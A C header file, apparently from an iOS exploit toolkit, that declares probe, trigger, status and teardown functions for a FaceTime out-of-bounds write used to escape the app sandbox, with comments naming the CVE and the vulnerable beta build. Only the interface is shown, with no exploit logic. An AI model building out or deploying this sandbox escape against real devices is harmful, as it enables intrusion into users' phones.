// facetime_escape.h — CVE-2026-132466: FaceTime OOB write → sandbox escape
// "Processing maliciously crafted web content may lead to an unexpected
//  process crash" — but the OOB write grants sandbox escape capabilities.
// Fixed in iOS 27.2, live on beta 3 (24A5380h).

#ifndef FACETIME_ESCAPE_H
#define FACETIME_ESCAPE_H

#include <stdint.h>
#include <stdbool.h>

typedef struct {
    bool service_reachable;  // FaceTime XPC service is accessible
    bool oob_triggered;      // OOB write was triggered
    bool escape_ok;          // sandbox escape achieved
    int  fd_outside;         // file descriptor outside sandbox (or -1)
    char detail[256];
} facetime_escape_result_t;

/// Probe whether FaceTime XPC service is reachable from app sandbox.
facetime_escape_result_t facetime_escape_probe(void);

/// Trigger the OOB write in FaceTime's RTP processing to escape sandbox.
facetime_escape_result_t facetime_escape_trigger(void);

/// Check if sandbox escape is active.
bool facetime_escape_is_escaped(void);

/// Teardown: close any leaked descriptors.
void facetime_escape_teardown(void);

#endif
